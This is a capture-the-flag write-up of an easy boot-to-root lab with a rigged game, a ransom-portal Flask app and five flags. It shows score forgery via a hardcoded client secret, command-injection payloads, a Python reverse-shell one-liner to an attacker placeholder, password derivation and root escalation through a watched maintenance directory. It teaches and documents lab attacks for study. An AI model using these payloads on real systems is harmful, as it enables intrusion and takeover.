<div align="center">

# 🎮 BOOT2ROOT: THE UNWINNABLE GAME

**`> A RIGGED GAME, A SHELL INJECTION, A ROOT WATCHER. FIVE FLAGS, ONE CHAIN.`**

![type](https://img.shields.io/badge/type-boot2root-ff6d00?style=for-the-badge&labelColor=000000)
![level](https://img.shields.io/badge/level-easy-ff6d00?style=for-the-badge&labelColor=000000)
![flags](https://img.shields.io/badge/flags-5%2F5-ff6d00?style=for-the-badge&labelColor=000000)
![status](https://img.shields.io/badge/status-rooted-ff6d00?style=for-the-badge&labelColor=000000)

</div>

---

## `$ whoami`

Write-up of an easy boot-to-root lab. The goal was to take back a town's files by compromising the machine behind a ransom portal, and to find out who really runs it. Five flags were hidden across the box.

## `$ cat findings.txt`

| Step | Weakness | Result |
|------|----------|--------|
| 1 | Client-side score signing with a secret shipped to the browser | Forged a winning score, **flag 1** |
| 2 | Unauthenticated OS command injection in the "recover" field (`shell=True`) | Code execution as `relay`, **flag 2** |
| 3 | Readable history and helper scripts | Found how the `operator` password is derived, **flag 3** |
| 4 | Deterministic password rotation (`hostname + fixed salt`) | Password for `operator` with no cracking, **flag 4** |
| 5 | Operator-writable `maintenance/` directory executed by a root process | Arbitrary code as root, **flag 5** |

## 📑 Table of contents

- [🔭 1. Recon](#-1-recon)
- [🕹️ 2. The game: client-side trust](#️-2-the-game-client-side-trust)
- [💉 3. File recovery: command injection](#-3-file-recovery-command-injection)
- [🗂️ 4. Enumeration as relay](#️-4-enumeration-as-relay)
- [🐚 5. Reverse shell and operator](#-5-reverse-shell-and-operator)
- [👑 6. Root via the maintenance watcher](#-6-root-via-the-maintenance-watcher)
- [📡 7. Who runs the relay](#-7-who-runs-the-relay)
- [🧾 Indicators](#-indicators)
- [🧭 MITRE ATT&CK mapping](#-mitre-attck-mapping)
- [💡 Lessons learned](#-lessons-learned)
- [🧰 Tools used](#-tools-used)

---

## 🔭 1. Recon

Attacker machine desktop and target scan:

![Attacker desktop](images/01-attackbox-desktop.png)

```bash
nmap -sC -sV -T4 <target>
```

Two open ports:

- `22/tcp`: OpenSSH 9.6p1 (Ubuntu), key-based auth only, no password login
- `31337/tcp`: a Flask (Werkzeug/Python) web app, titled "Ransom Portal"

![nmap results](images/02-nmap-scan-results.png)

## 🕹️ 2. The game: client-side trust

The portal on port 31337 serves a small reaction game: click the highlighted cell before time runs out. The round time shrinks geometrically, so the game becomes unwinnable quickly.

![Portal game](images/03-ransom-portal-game.png)

In the browser developer tools (Network tab) the game POSTs the final score to `/api/score` as JSON `{"score": N, "sig": "<hex>"}`.

![Score request in Network tab](images/04-network-tab-score-request.png)

![Request headers](images/05-score-request-headers.png)

![Request body](images/06-score-request-body.png)

Reading the page's `game.js` revealed the full client-side logic, including a **hardcoded signing secret**:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  ...
}
```

![game.js source](images/07-game-js-source.png)

The signature is just `HMAC-SHA256(SCORE_SECRET, score)`, computed entirely client-side and trusted blindly by the server. Any score can be forged. An equivalent way to compute a signature for any score outside the browser:

```bash
printf '%s' 1000 | openssl dgst -sha256 -hmac "yeti-loves-round-numbers"
```

A forged score was accepted by the server (`won: true`):

![Forged score accepted](images/08-forged-score-curl-won-true.png)

The vault is locked before a win:

![Vault not yet won](images/09-vault-page-not-yet-won.png)

In the browser console on the portal page itself (so the session cookie is already present):

```js
submitScore(1000)
```

The server accepted it as a win and redirected to `/vault`, which displayed **flag 1** `THM{never_trust_a_client_side_scoreboard}` and a file recovery form.

![Vault with flag 1 and recovery form](images/10-vault-flag1-and-file-recovery-form.png)

## 💉 3. File recovery: command injection

The `/vault` page exposes a "File recovery" form: enter a household name and the relay looks up and restores an encrypted bundle for that name (the example given was `creekside_inn`).

![Recovery form close-up](images/11-file-recovery-form-closeup.png)

![Recovery of a valid name](images/12-recover-creekside-inn-success.png)

The request, captured in the Network tab, is a POST to `/api/recover` (`application/x-www-form-urlencoded`, field `household`):

![Recover request headers](images/13-recover-network-request-headers.png)

![Request headers with cookie](images/14-recover-request-headers-cookie.png)

![Not found response](images/15-recover-response-not-found.png)

Testing with `test; id` as the household name returned the normal "not found" message **plus the output of `id`**:

```
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

![Command injection confirmed](images/16-command-injection-id-confirmed.png)

This confirms unauthenticated OS command injection, running as user `relay`.

## 🗂️ 4. Enumeration as relay

Basic orientation through the injection (`pwd`, `ls`):

![pwd and ls in the app directory](images/17-pwd-ls-relay-app-dir.png)

Reading the application source (`cat` on the app file) confirmed the cause:

```python
cmd = "/opt/cypher-stream/recover.sh " + household
out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10).decode(errors="replace")
```

The `household` parameter is concatenated directly into a shell command with `shell=True`, with no sanitisation.

![app.py source](images/18-cat-app-py-source.png)

Listing the home directory and the application folder:

```
test; ls -la /home/relay /opt/cypher-stream
```

![Directory listing](images/19-ls-home-relay-opt-cypher-stream.png)

Notable files: `flag_enum.txt`, `keygen.py`, `recover.sh`, `relay-maintenance-runner.py` (owned by root) and `/home/relay/.bash_history`.

Reading the user flag:

```
test; cat /home/relay/user.txt
```

**Flag 2:** `THM{the_stream_gives_up_its_files}`

![user.txt](images/20-flag2-user-txt.png)

Reading the history and the enumeration file:

```
test; cat /home/relay/.bash_history /opt/cypher-stream/flag_enum.txt
```

The history shows an earlier session: `whoami`, listing directories, reading `keygen.py`, running `python3 keygen.py`, then `su operator`. `flag_enum.txt` holds **flag 3** `THM{the_key_was_hiding_in_the_comments}`.

![bash history and flag_enum.txt](images/21-bash-history-and-flag-enum.png)

Reading `keygen.py` through the same injection (`test; cat /opt/cypher-stream/keygen.py`):

```python
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
```

![keygen.py source](images/22-keygen-py-source.png)

It is a deterministic rotation utility for the `operator` account: SHA-256 of `hostname + a fixed salt`, first 16 hex characters. The salt sits in the file itself, so the password can be derived without cracking anything. Running it through the injection:

```
test; python3 /opt/cypher-stream/keygen.py
```

returned the current operator password (16 hex characters).

![keygen output](images/23-keygen-output-operator-password.png)

## 🐚 5. Reverse shell and operator

SSH accepts keys only, so a reverse shell was used. Listener on the attacker machine:

```bash
nc -lvnp 4444
```

Triggered through the same injection field:

```
test; python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<attacker_ip>",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
```

![Reverse shell received](images/24-reverse-shell-received.png)

From the shell as `relay`:

```bash
su operator
```

using the password from `keygen.py`, landed as `operator` (uid 1002).

![su operator](images/25-su-operator-success.png)

```bash
whoami; id; sudo -l
```

`sudo -l` confirmed `operator` has no sudo rights.

![whoami, id and sudo -l](images/26-whoami-id-sudo-l-operator.png)

The first attempt to read the operator's files ran in the wrong shell (as `relay`) and returned "No such file or directory". They had to be read as `operator`.

![Wrong shell attempt](images/27-ls-home-operator-wrong-shell.png)

The `README` in the operator's home explains the privilege escalation path:

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

It also contained **flag 4** `THM{same_recipe_every_time}`.

![README with flag 4 and maintenance directory](images/28-readme-flag4-maintenance-dir.png)

## 👑 6. Root via the maintenance watcher

`ps aux` as `operator` shows a root-owned process:

```
root  606  ... /usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
```

![ps aux, maintenance runner as root](images/29-ps-aux-maintenance-runner-root.png)

The script watches the operator-writable `~/maintenance/` directory and executes whatever is dropped there as root within seconds, then removes it. A proof of concept was dropped at `~/maintenance/task.sh` and made executable:

```bash
#!/bin/bash
id > /tmp/proof.txt
```

![Dropping task.sh](images/30-drop-task-sh-command.png)

After a short wait, `/tmp/proof.txt` contained:

```
uid=0(root) gid=0(root) groups=0(root)
```

![proof.txt shows root](images/31-proof-txt-uid-root.png)

The same technique read the root-owned files:

```bash
#!/bin/bash
ls -la /root > /tmp/rootls.txt
cat /root/*.txt > /tmp/rootcat.txt 2>&1
chmod 644 /tmp/rootls.txt /tmp/rootcat.txt
```

`/root/root.txt` contained **flag 5** `THM{the_yeti_trusted_too_soon}`.

![Root listing and flag 5](images/32-root-ls-and-flag5.png)

## 📡 7. Who runs the relay

`/root/callback.conf`, read the same way, ties the box back to the story. It says the relay reports hourly to an external uplink (`relay.mt-ransommit[.]summit`, port `9443`) under a named operator handle, with a ransom note line. The relay is therefore run by an external actor, not by the town.

![callback.conf](images/33-callback-conf-uplink.png)

---

## 🧾 Indicators

| Type | Value |
|------|-------|
| Web app | Flask on `31337/tcp`, endpoints `/api/score`, `/vault`, `/api/recover` |
| Hardcoded secrets | `SCORE_SECRET` in `game.js`, `ROTATION_SALT` in `keygen.py` |
| Injection point | `household` parameter, `shell=True` in `app.py` |
| Privilege path | `~/maintenance/` executed by `relay-maintenance-runner.py` (PID 606, root) |
| Uplink | `relay.mt-ransommit[.]summit:9443` |
| Local accounts | `relay` (uid 1001), `operator` (uid 1002) |

## 🧭 MITRE ATT&CK mapping

| Technique | ID | Where |
|-----------|----|-------|
| Exploit Public-Facing Application | T1190 | Command injection in `/api/recover` |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | Injected shell commands, reverse shell |
| Unsecured Credentials: Credentials In Files | T1552.001 | Hardcoded secret and salt in readable files |
| Valid Accounts: Local Accounts | T1078.003 | `su operator` with the derived password |
| Command and Control: Application Layer Protocol | T1071 | Relay uplink to an external host |
| Abuse Elevation Control Mechanism | T1548 | Root watcher executing a writable directory |

## 💡 Lessons learned

- Never trust a value or signature computed and verified with a secret shipped to the client. Verify scoring, entitlements and similar checks server-side.
- Never build shell commands by string concatenation with user input, especially with `shell=True`. Use parameterised subprocess calls or an allowlist.
- A secret or salt in a readable script's comments is not secret once a lower-privileged account is compromised.
- A deterministic password scheme is only as strong as its inputs. If the source is readable, the password can be derived without cracking.
- A directory writable by a low-privileged user but executed by a root process is a direct privilege escalation path.

## 🧰 Tools used

- `nmap`
- Firefox developer tools (Network, Console, Debugger)
- `curl`, `openssl` (HMAC)
- `netcat` (reverse shell listener)
- Manual command injection through a web form, then the root maintenance watcher

---

<div align="center">

**exploitcartel ⚡ never trust the client, never run what you can't verify**

</div>
